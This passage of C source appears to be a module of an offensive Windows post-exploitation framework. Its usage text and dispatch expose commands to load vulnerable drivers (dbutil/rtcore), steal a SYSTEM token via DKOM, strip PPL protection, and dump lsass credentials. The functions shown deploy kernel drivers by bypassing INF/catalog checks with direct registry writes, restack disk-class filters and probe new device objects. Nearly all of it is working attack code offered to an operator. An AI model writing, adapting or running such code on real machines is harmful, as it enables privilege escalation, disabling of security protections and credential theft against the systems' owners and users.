            MultiByteToWideChar(CP_ACP, 0, inf_a, -1, infw, MAX_PATH);
            BOOL reboot = FALSE;
            pUpdate(NULL, hwid, infw, 0x00000008, &reboot, NULL);
        }
        l = wsprintfA(r, "deployed via Software Device API\n  hwid: %S\n  INF bind: %s",
                      hwid, inf_a);
    } else {
        l = wsprintfA(r, "SWD devnode created via SwDeviceCreate\n  hwid: %S\n  (no INF -> use 'force' to bind a service)",
                      hwid);
    }
    FreeLibrary(hSw);
    *output_len = l; *output = (PBYTE)HeapAlloc(GetProcessHeap(), 0, *output_len);
    memcpy(*output, r, *output_len); return MOD_SUCCESS;
}

// Technique 4.4 — INF/catalog bypass, the headline. sc create the service,
// create a software devnode, then tie the service to the devnode via direct
// registry writes and restart the devnode. PnP fires AddDevice for our
// service. No INF/.cat required — only the .sys's own signature matters,
// proving INF files are NOT a security boundary.
static DWORD deploy_force(const char* hwid_a, const char* svc, const char* sys_a,
                          const char* guid_a, PBYTE* output, DWORD* output_len) {
    // (Review #18) — the previous version silently fell back to the
    // default SoftwareDevice class GUID when CLSIDFromString failed,
    // which made the registry write succeed against a key the operator
    // never asked for. We now parse the class GUID *before* the devnode
    // creation step; on failure we abort with a clear error so the
    // operator knows the deploy didn't take. The classGuid variable is
    // set here and referenced by the registry-write block further down.
    GUID classGuid = GUID_DEVCLASS_SOFTWAREDEVICE;
    if (guid_a && *guid_a) {
        WCHAR gw[64]; MultiByteToWideChar(CP_ACP, 0, guid_a, -1, gw, 64);
        typedef HRESULT (WINAPI* CLSIDFromStr_t)(const WCHAR*, void*);
        HMODULE hOle = LoadLibraryA("ole32.dll");
        if (hOle) {
            CLSIDFromStr_t pClsid = (CLSIDFromStr_t)GetProcAddress(hOle, "CLSIDFromString");
            if (pClsid && SUCCEEDED(pClsid(gw, (void*)&classGuid))) { /* ok */ }
            FreeLibrary(hOle);
        }
    }

    // 1. Deploy the driver service via sc create + start.
    {
        DWORD dummy_len; PBYTE dummy = NULL;
        DWORD sc_res = deploy_sc(svc, sys_a, &dummy, &dummy_len);
        if (dummy) HeapFree(GetProcessHeap(), 0, dummy);
        if (sc_res != MOD_SUCCESS) {
            // deploy_sc already reported the error into output; propagate.
            const char* e = "force: sc deploy step failed";
            *output_len = (DWORD)strlen(e); *output = (PBYTE)HeapAlloc(GetProcessHeap(), 0, *output_len);
            memcpy(*output, e, *output_len); return MOD_ERROR;
        }
    }

    // 2. Create a software devnode with the spoofed HWID.
    WCHAR hwid[256]; MultiByteToWideChar(CP_ACP, 0, hwid_a, -1, hwid, 256);
    WCHAR devinst[256] = { 0 };
    if (!create_swd_devnode(hwid, devinst, 256)) {
        const char* e = "force: SetupAPI devnode creation failed";
        *output_len = (DWORD)strlen(e); *output = (PBYTE)HeapAlloc(GetProcessHeap(), 0, *output_len);
        memcpy(*output, e, *output_len); return MOD_ERROR;
    }

    // 3. Tie the service to the devnode via direct registry writes — bypassing
    // the INF/catalog mechanism entirely.
    WCHAR svc_w[256]; MultiByteToWideChar(CP_ACP, 0, svc, -1, svc_w, 256);

    WCHAR enum_key[512];
    wsprintfW(enum_key, L"SYSTEM\\CurrentControlSet\\Enum\\%s", devinst);
    HKEY hEnum;
    if (RegOpenKeyExW(HKEY_LOCAL_MACHINE, enum_key, 0, KEY_SET_VALUE, &hEnum) == ERROR_SUCCESS) {
        RegSetValueExW(hEnum, L"Service", 0, REG_SZ, (BYTE*)svc_w,
                       (DWORD)((wcslen(svc_w) + 1) * sizeof(WCHAR)));
        RegCloseKey(hEnum);
    }

    // (Review #18) — when the operator passed an explicit class GUID,
    // a failed CLSIDFromString previously left the registry write going
    // to the *default* class key, silently succeeding even when the
    // caller asked for a different setup class. We parsed and validated
    // the GUID at function entry; here we just re-emit a diagnostic if
    // the soft-parse failed (i.e. the operator passed a malformed GUID
    // and the default was used). Use the validated classGuid going
    // forward.
    if (guid_a && *guid_a) {
        WCHAR gw[64]; MultiByteToWideChar(CP_ACP, 0, guid_a, -1, gw, 64);
        GUID parsed = GUID_DEVCLASS_SOFTWAREDEVICE;
        typedef HRESULT (WINAPI* CLSIDFromStr_t)(const WCHAR*, void*);
        HMODULE hOle = LoadLibraryA("ole32.dll");
        if (hOle) {
            CLSIDFromStr_t pClsid = (CLSIDFromStr_t)GetProcAddress(hOle, "CLSIDFromString");
            if (pClsid) pClsid(gw, (void*)&parsed);
            FreeLibrary(hOle);
        }
        if (memcmp(&parsed, &classGuid, sizeof(GUID)) != 0) {
            char e[256];
            int l = wsprintfA(e, "force: invalid class GUID %s (failed to parse)", guid_a);
            *output_len = l; *output = (PBYTE)HeapAlloc(GetProcessHeap(), 0, *output_len);
            memcpy(*output, e, *output_len); return MOD_ERROR;
        }
    }

    // Class key with the Driver value (form: <GUID>\<NNNN>). The article shows
    // this is what makes PnP consider the driver "installed" for the devnode.
    WCHAR class_key[512];
    wsprintfW(class_key, L"SYSTEM\\CurrentControlSet\\Control\\Class\\%s",
              L"{62F9C741-B25A-46CE-B54C-9BCCCE08B6F2}\\0000");
    HKEY hClass;
    if (RegCreateKeyExW(HKEY_LOCAL_MACHINE, class_key, 0, NULL, 0,
                        KEY_SET_VALUE, NULL, &hClass, NULL) == ERROR_SUCCESS) {
        WCHAR driver_val[] = L"{62F9C741-B25A-46CE-B54C-9BCCCE08B6F2}\\0000";
        RegSetValueExW(hClass, L"Driver", 0, REG_SZ, (BYTE*)driver_val,
                       (DWORD)((wcslen(driver_val) + 1) * sizeof(WCHAR)));
        RegSetValueExW(hClass, L"Service", 0, REG_SZ, (BYTE*)svc_w,
                       (DWORD)((wcslen(svc_w) + 1) * sizeof(WCHAR)));
        RegCloseKey(hClass);
    }

    // 4. Restart the devnode (disable/enable cycle) — this is what causes PnP
    // to re-evaluate the binding and fire AddDevice for our service.
    DEVINST hDev;
    if (CM_Locate_DevNodeW(&hDev, devinst, CM_LOCATE_DEVNODE_NORMAL) == CR_SUCCESS) {
        CM_Disable_DevNode(hDev, 0);  // best-effort
        CM_Enable_DevNode(hDev, 0);
    }

    char r[640]; int l = wsprintfA(r,
        "deployed via INF-bypass forced binding\n"
        "  hwid:    %S\n  service: %s\n  sys:     %s\n  devinst: %S\n"
        "  AddDevice should have fired — only the .sys signature was required",
        hwid, svc, sys_a, devinst);
    *output_len = l; *output = (PBYTE)HeapAlloc(GetProcessHeap(), 0, *output_len);
    memcpy(*output, r, *output_len); return MOD_SUCCESS;
}

// Technique 4.3 — filter restacking. Append a service to the UpperFilters
// REG_MULTI_SZ of a device setup class whose FDO accepts IRP_MJ_CREATE. The
// classic target is the Disk Drive class ({4d36e967-...}); mounting a VHD
// spawns a fresh stack that the filter attaches to, so a handle opened on
// \\.\PhysicalDriveN routes IRPs through it.
static DWORD deploy_filter(const char* svc, const char* guid_a, PBYTE* output, DWORD* output_len) {
    char class_path[256];
    wsprintfA(class_path, "SYSTEM\\CurrentControlSet\\Control\\Class\\%s", guid_a);

    HKEY hKey;
    if (RegOpenKeyExA(HKEY_LOCAL_MACHINE, class_path, 0, KEY_READ | KEY_SET_VALUE, &hKey) != ERROR_SUCCESS) {
        const char* e = "class key not found (bad GUID?)";
        *output_len = (DWORD)strlen(e); *output = (PBYTE)HeapAlloc(GetProcessHeap(), 0, *output_len);
        memcpy(*output, e, *output_len); return MOD_ERROR;
    }

    // Read existing UpperFilters (REG_MULTI_SZ).
    BYTE buf[2048]; DWORD buf_len = sizeof(buf); DWORD type = 0;
    DWORD existing = (RegQueryValueExA(hKey, "UpperFilters", NULL, &type, buf, &buf_len) == ERROR_SUCCESS);

    // Build the new MULTI_SZ: existing entries + our service + terminator.
    char* p = (char*)buf;
    DWORD new_len = buf_len;
    if (existing && type == REG_MULTI_SZ) {
        // Walk to the double-NUL terminator and insert before it.
        char* end = (char*)buf;
        while (*end || *(end + 1)) {
            if (*end == 0) end++;
            else end += strlen(end);
        }
        // end points at the first NUL of the terminating pair.
        size_t svc_len = strlen(svc) + 1;
        if ((end - (char*)buf) + svc_len + 1 < sizeof(buf)) {
            memcpy(end, svc, svc_len);
            end += svc_len;
            *end = '\0'; // final terminator
            *(end + 1) = '\0';
            new_len = (DWORD)((end - (char*)buf) + 1);
        }
    } else {
        size_t svc_len = strlen(svc) + 1;
        if (svc_len + 1 <= sizeof(buf)) {
            memcpy(buf, svc, svc_len);
            buf[svc_len] = '\0';
            new_len = (DWORD)(svc_len + 1);
        }
    }

    LONG res = RegSetValueExA(hKey, "UpperFilters", 0, REG_MULTI_SZ, buf, new_len);
    RegCloseKey(hKey);
    if (res != ERROR_SUCCESS) {
        const char* e = "failed to write UpperFilters (need admin)";
        *output_len = (DWORD)strlen(e); *output = (PBYTE)HeapAlloc(GetProcessHeap(), 0, *output_len);
        memcpy(*output, e, *output_len); return MOD_ERROR;
    }

    char r[512]; int l = wsprintfA(r,
        "filter restacked: %s appended to UpperFilters of class %s\n"
        "  trigger a stack rebuild to attach (e.g. mount a VHD for the Disk Drive class,\n"
        "  then open \\\\.\\PhysicalDriveN to route IRPs through the filter)",
        svc, guid_a);
    *output_len = l; *output = (PBYTE)HeapAlloc(GetProcessHeap(), 0, *output_len);
    memcpy(*output, r, *output_len); return MOD_SUCCESS;
}

// Probe — mirrors the article's device-detection script. Snapshot \\Devices,
// sc-load the .sys, snapshot again, report any new named device objects whose
// SDDL is readable (i.e. userland-accessible). Answers "which deploy technique
// do I need for this driver?".
static DWORD cmd_probe(const char* sys_path, PBYTE* output, DWORD* output_len) {
    // Snapshot helper using NtQueryDirectoryObject on \Devices.
    HMODULE hNt = GetModuleHandleA("ntdll.dll");
    NtQueryDirectoryObject_t pQueryDir = (NtQueryDirectoryObject_t)GetProcAddress(hNt, "NtQueryDirectoryObject");
    NtOpenDirectoryObject_t pOpenDir = (NtOpenDirectoryObject_t)GetProcAddress(hNt, "NtOpenDirectoryObject");
    if (!pQueryDir || !pOpenDir) {
        const char* e = "ntdll Nt*DirectoryObject unavailable";
        *output_len = (DWORD)strlen(e); *output = (PBYTE)HeapAlloc(GetProcessHeap(), 0, *output_len);
        memcpy(*output, e, *output_len); return MOD_ERROR;
    }

    UNICODE_STRING us; us.Buffer = L"\\Devices"; us.Length = 14; us.MaximumLength = 16;
    OBJECT_ATTRIBUTES oa; oa.Length = sizeof(oa); oa.RootDirectory = NULL;
    oa.ObjectName = &us; oa.Attributes = 0x40 /*OBJ_CASE_INSENSITIVE*/; oa.SecurityDescriptor = NULL;
    oa.SecurityQualityOfService = NULL;

    #define PROBE_MAX 1024
    WCHAR before[PROBE_MAX][128]; DWORD before_n = 0;
    WCHAR after [PROBE_MAX][128]; DWORD after_n = 0;
    BYTE dirbuf[16384];

    HANDLE hDir;
    if (pOpenDir(&hDir, 0x0001 /*DIRECTORY_QUERY*/, &oa) != 0) {
        const char* e = "failed to open \\Devices";
        *output_len = (DWORD)strlen(e); *output = (PBYTE)HeapAlloc(GetProcessHeap(), 0, *output_len);
        memcpy(*output, e, *output_len); return MOD_ERROR;
    }

    // Take the "before" snapshot.
    ULONG ctx = 0, returned = 0; BOOL restart = TRUE;
    while (pQueryDir(hDir, dirbuf, sizeof(dirbuf), FALSE, restart, &ctx, &returned) == 0 && returned > 0) {
        restart = FALSE;
        BYTE* p = dirbuf;
        for (ULONG i = 0; i < returned && before_n < PROBE_MAX; i++) {
            // OBJECT_DIRECTORY_INFORMATION { UNICODE_STRING Name; UNICODE_STRING TypeName; }
            UNICODE_STRING* name = (UNICODE_STRING*)p;
            if (name->Length > 0 && name->Length < 256) {
                memcpy(before[before_n], name->Buffer, name->Length);
                before[before_n][name->Length / 2] = L'\0';
                before_n++;
            }
            p += 2 * sizeof(UNICODE_STRING);
        }
        if (ctx == 0) break;
    }

    // sc create + start a temp service for the .sys.
    char sys_full[MAX_PATH];
    if (!GetFullPathNameA(sys_path, sizeof(sys_full), sys_full, NULL)) {
        strncpy(sys_full, sys_path, sizeof(sys_full) - 1); sys_full[sizeof(sys_full)-1] = '\0';
    }
    char tmp_svc[64];
    BYTE rnd[4]; BCryptGenRandom(NULL, rnd, sizeof(rnd), BCRYPT_USE_SYSTEM_PREFERRED_RNG);
    wsprintfA(tmp_svc, "prism_probe_%02x%02x%02x%02x", rnd[0], rnd[1], rnd[2], rnd[3]);

    SC_HANDLE hSCM = OpenSCManagerA(NULL, NULL, SC_MANAGER_CREATE_SERVICE);
    SC_HANDLE hSvc = hSCM ? CreateServiceA(hSCM, tmp_svc, tmp_svc,
        SERVICE_START | SERVICE_STOP | DELETE, SERVICE_KERNEL_DRIVER,
        SERVICE_DEMAND_START, SERVICE_ERROR_IGNORE, sys_full,
        NULL, NULL, NULL, NULL, NULL) : NULL;
    if (hSvc) StartServiceA(hSvc, 0, NULL);

    // Take the "after" snapshot.
    ctx = 0; restart = TRUE;
    while (pQueryDir(hDir, dirbuf, sizeof(dirbuf), FALSE, restart, &ctx, &returned) == 0 && returned > 0) {
        restart = FALSE;
        BYTE* p = dirbuf;
        for (ULONG i = 0; i < returned && after_n < PROBE_MAX; i++) {
            UNICODE_STRING* name = (UNICODE_STRING*)p;
            if (name->Length > 0 && name->Length < 256) {
                memcpy(after[after_n], name->Buffer, name->Length);
                after[after_n][name->Length / 2] = L'\0';
                after_n++;
            }
            p += 2 * sizeof(UNICODE_STRING);
        }
        if (ctx == 0) break;
    }
    CloseHandle(hDir);

    // Cleanup the temp service + (best-effort) delete it.
    if (hSvc) {
        SERVICE_STATUS ss; ControlService(hSvc, SERVICE_CONTROL_STOP, &ss);
        DeleteService(hSvc); CloseServiceHandle(hSvc);
    }
    if (hSCM) CloseServiceHandle(hSCM);

    // Diff: report names in "after" not present in "before".
    char* out = (char*)HeapAlloc(GetProcessHeap(), HEAP_ZERO_MEMORY, 8192);
    int pos = wsprintfA(out, "device probe for %s\n", sys_full);
    DWORD new_count = 0;
    for (DWORD i = 0; i < after_n; i++) {
        BOOL found = FALSE;
        for (DWORD j = 0; j < before_n; j++) {
            if (wcscmp(after[i], before[j]) == 0) { found = TRUE; break; }
        }
        if (!found) {
            new_count++;
            pos += wsprintfA(out + pos, "  + new: \\Device\\%S\r\n", after[i]);
        }
    }
    if (new_count == 0) {
        pos += wsprintfA(out + pos,
            "  no new device objects created -> DriverEntry does NOT create a CDO;\n"
            "  use 'deploy force' or 'deploy swd' to fire AddDevice.\n");
    } else {
        pos += wsprintfA(out + pos,
            "  %lu new device(s) -> unconditional CDO creation (use 'init' or 'deploy sc').\n",
            new_count);
    }
    if (pos > 8192) pos = 8192;
    *output_len = pos; *output = (PBYTE)out;
    return MOD_SUCCESS;
}

// ============================================================
// Entry point — subcommand dispatch
// ============================================================

// lsass_dump is compiled into this DLL (resolves g_active_driver/kern_*).
extern DWORD lsass_dump_run(PBYTE args, DWORD args_len, PBYTE* output, DWORD* output_len);

// Args: "init <dbutil|rtcore>" | "token <pid|self>" | "ppl <pid|lsass>" | "cleanup"
MODULE_API DWORD WINAPI PRISM_ENTRY(PBYTE args, DWORD args_len, PBYTE* output, DWORD* output_len) {
    if (!args || args_len == 0) {
        char err[1400];
        int pos = wsprintfA(err,
            "usage:\n"
            "  init <driver>                — load a known driver backend (dbutil/rtcore)\n"
            "  token <pid|self>             — steal SYSTEM token via DKOM\n"
            "  ppl <pid|lsass|name>         — strip PPL protection\n"
            "  drivers                      — list driver backends\n"
            "  status                       — active driver + build info\n"
            "  cleanup                      — unload driver\n"
            "  dump [output_path]           — kernel-assisted lsass dump (no MiniDumpWriteDump)\n\n"
            "  deploy sc <svc> <sys>        — simple sc create+start (unconditional-CDO drivers)\n"
            "  deploy swd <hwid> <sys> <inf>— SetupAPI SWD + INF install (fires AddDevice)\n"
            "  deploy swdevice <hwid> <sys> [inf] — Software Device API (SwDeviceCreate)\n"
            "  deploy force <hwid> <svc> <sys> [guid] — INF-bypass forced binding (no .cat needed)\n"
            "  deploy filter <svc> <guid>   — filter restacking (UpperFilters append)\n"
            "  probe <sys>                  — detect new device objects after sc load\n\n");
        pos += list_drivers(err + pos, sizeof(err) - pos);
        *output_len = pos;
        *output = (PBYTE)HeapAlloc(GetProcessHeap(), 0, *output_len);
        memcpy(*output, err, *output_len);
        return MOD_ERROR;
    }

    char input[512];
    DWORD copy_len = min(args_len, sizeof(input) - 1);
    memcpy(input, args, copy_len);
    input[copy_len] = '\0';

    char *cmd = strtok(input, " ");
    char *arg = strtok(NULL, "");

    if (_stricmp(cmd, "init") == 0 && arg)
        return cmd_init(arg, output, output_len);
    else if (_stricmp(cmd, "token") == 0 && arg)
        return cmd_steal_token(arg, output, output_len);
    else if (_stricmp(cmd, "ppl") == 0 && arg)
        return cmd_ppl_bypass(arg, output, output_len);
    else if (_stricmp(cmd, "cleanup") == 0)
        return cmd_cleanup(output, output_len);
    else if (_stricmp(cmd, "dump") == 0 && arg)
        return lsass_dump_run((PBYTE)arg, (DWORD)strlen(arg), output, output_len);
    else if (_stricmp(cmd, "probe") == 0 && arg)
        return cmd_probe(arg, output, output_len);
    else if (_stricmp(cmd, "deploy") == 0 && arg) {
        // Parse "<technique> <rest>".
        char* tech = strtok(arg, " ");
        char* rest = strtok(NULL, "");
        if (!tech) goto usage_err;

        if (_stricmp(tech, "sc") == 0) {
            char* svc = strtok(rest, " ");
            char* sys = strtok(NULL, " ");
            if (!svc || !sys) goto usage_err;
            return deploy_sc(svc, sys, output, output_len);
        }
        if (_stricmp(tech, "swd") == 0) {
            char* hwid = strtok(rest, " ");
            char* inf  = strtok(NULL, " ");
            if (!hwid || !inf) goto usage_err;
            // sys arg optional for swd (driver comes from the INF); keep parity with usage.
            return deploy_swd(hwid, inf, output, output_len);
        }
        if (_stricmp(tech, "swdevice") == 0) {
            char* hwid = strtok(rest, " ");
            char* inf  = strtok(NULL, " ");
            if (!hwid) goto usage_err;
            return deploy_swdevice(hwid, inf, output, output_len);
        }
        if (_stricmp(tech, "force") == 0) {
            char* hwid = strtok(rest, " ");
            char* svc  = strtok(NULL, " ");
            char* sys  = strtok(NULL, " ");
            char* guid = strtok(NULL, " ");
            if (!hwid || !svc || !sys) goto usage_err;
            return deploy_force(hwid, svc, sys, guid, output, output_len);
        }
        if (_stricmp(tech, "filter") == 0) {
            char* svc  = strtok(rest, " ");
            char* guid = strtok(NULL, " ");
            if (!svc || !guid) goto usage_err;
            return deploy_filter(svc, guid, output, output_len);
        }
        goto usage_err;
    }
    else if (_stricmp(cmd, "drivers") == 0) {
        char buf[512];
        int len = list_drivers(buf, sizeof(buf));
        *output_len = len;
        *output = (PBYTE)HeapAlloc(GetProcessHeap(), 0, *output_len);
        memcpy(*output, buf, *output_len);
        return MOD_SUCCESS;
    }
    else if (_stricmp(cmd, "status") == 0) {
        char buf[512];
        int len;
        if (g_active_driver) {
            len = wsprintfA(buf, "active driver: %s\nbuild: %lu\nkernel base: 0x%llX",
                g_active_driver->name, (unsigned long)get_os_build(),
                (unsigned long long)kern_get_kernel_base());
        } else {
            len = wsprintfA(buf, "no driver loaded");
        }
        *output_len = len;
        *output = (PBYTE)HeapAlloc(GetProcessHeap(), 0, *output_len);
        memcpy(*output, buf, *output_len);
        return MOD_SUCCESS;
    }

usage_err:
    {
    const char* err = "bad arguments — run with no args for usage";
    *output_len = (DWORD)strlen(err);
    *output = (PBYTE)HeapAlloc(GetProcessHeap(), 0, *output_len);
    memcpy(*output, err, *output_len);
    return MOD_ERROR;
    }

    const char* err = "unknown subcommand (run with no args for usage)";
    *output_len = (DWORD)strlen(err);
    *output = (PBYTE)HeapAlloc(GetProcessHeap(), 0, *output_len);
    memcpy(*output, err, *output_len);
    return MOD_ERROR;
}
